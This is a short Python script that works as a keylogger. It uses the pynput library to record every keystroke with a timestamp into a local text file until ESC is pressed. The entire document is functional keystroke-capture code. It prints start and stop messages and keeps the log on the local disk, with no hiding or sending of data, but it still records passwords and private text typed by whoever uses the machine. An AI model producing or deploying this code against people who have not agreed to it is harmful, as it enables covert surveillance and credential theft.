from pynput import keyboard
from datetime import datetime

log_file = "keystroke_log.txt"

def on_press(key):
    with open(log_file, "a") as file:
        time_stamp = datetime.now().strftime("%Y-%m-%d %H:%M:%S")
        try:
            file.write(f"{time_stamp} - {key.char}\n")
        except AttributeError:
            file.write(f"{time_stamp} - {key}\n")

print("Keylogging started...")
print("Press ESC to stop the program.")

def on_release(key):
    if key == keyboard.Key.esc:
        print("Keylogging stopped.")
        return False
    
with keyboard.Listener(on_press=on_press, on_release=on_release) as listener:
    listener.join()
